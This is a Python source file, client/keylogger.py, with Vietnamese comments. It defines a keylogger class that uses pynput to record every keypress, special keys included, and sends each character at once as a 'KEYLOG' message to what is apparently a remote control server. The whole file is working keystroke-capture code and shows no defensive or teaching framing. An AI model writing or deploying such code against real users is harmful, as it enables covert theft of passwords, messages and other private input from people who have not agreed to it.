# client/keylogger.py
from pynput import keyboard
from common.protocol import create_message

class KeyLogger:
    def __init__(self, client_id, send_func):
        self.client_id = client_id
        self.send_func = send_func
        self.running = False
        self.listener = None

    def on_press(self, key):
        if not self.running:
            return
        try:
            char = key.char  # Phím chữ hoặc số
        except AttributeError:
            # Các phím đặc biệt
            if key == keyboard.Key.space:
                char = " "
            elif key == keyboard.Key.enter:
                char = "\n"
            elif key == keyboard.Key.tab:
                char = "\t"
            else:
                char = f"[{key.name}]"

        # Gửi ngay mỗi khi nhấn 1 phím
        msg = create_message("DATA", "KEYLOG", {"log": char}, self.client_id)
        self.send_func(msg.encode('utf-8'))

    def start(self):
        if self.running:
            return
        self.running = True
        self.listener = keyboard.Listener(on_press=self.on_press)
        self.listener.start()
        print(f"[KEYLOGGER] Đã bắt đầu ghi phím (chế độ từng ký tự) cho {self.client_id}")

    def stop(self):
        if not self.running:
            return
        self.running = False
        if self.listener:
            self.listener.stop()
        print(f"[KEYLOGGER] Đã dừng ghi phím cho {self.client_id}")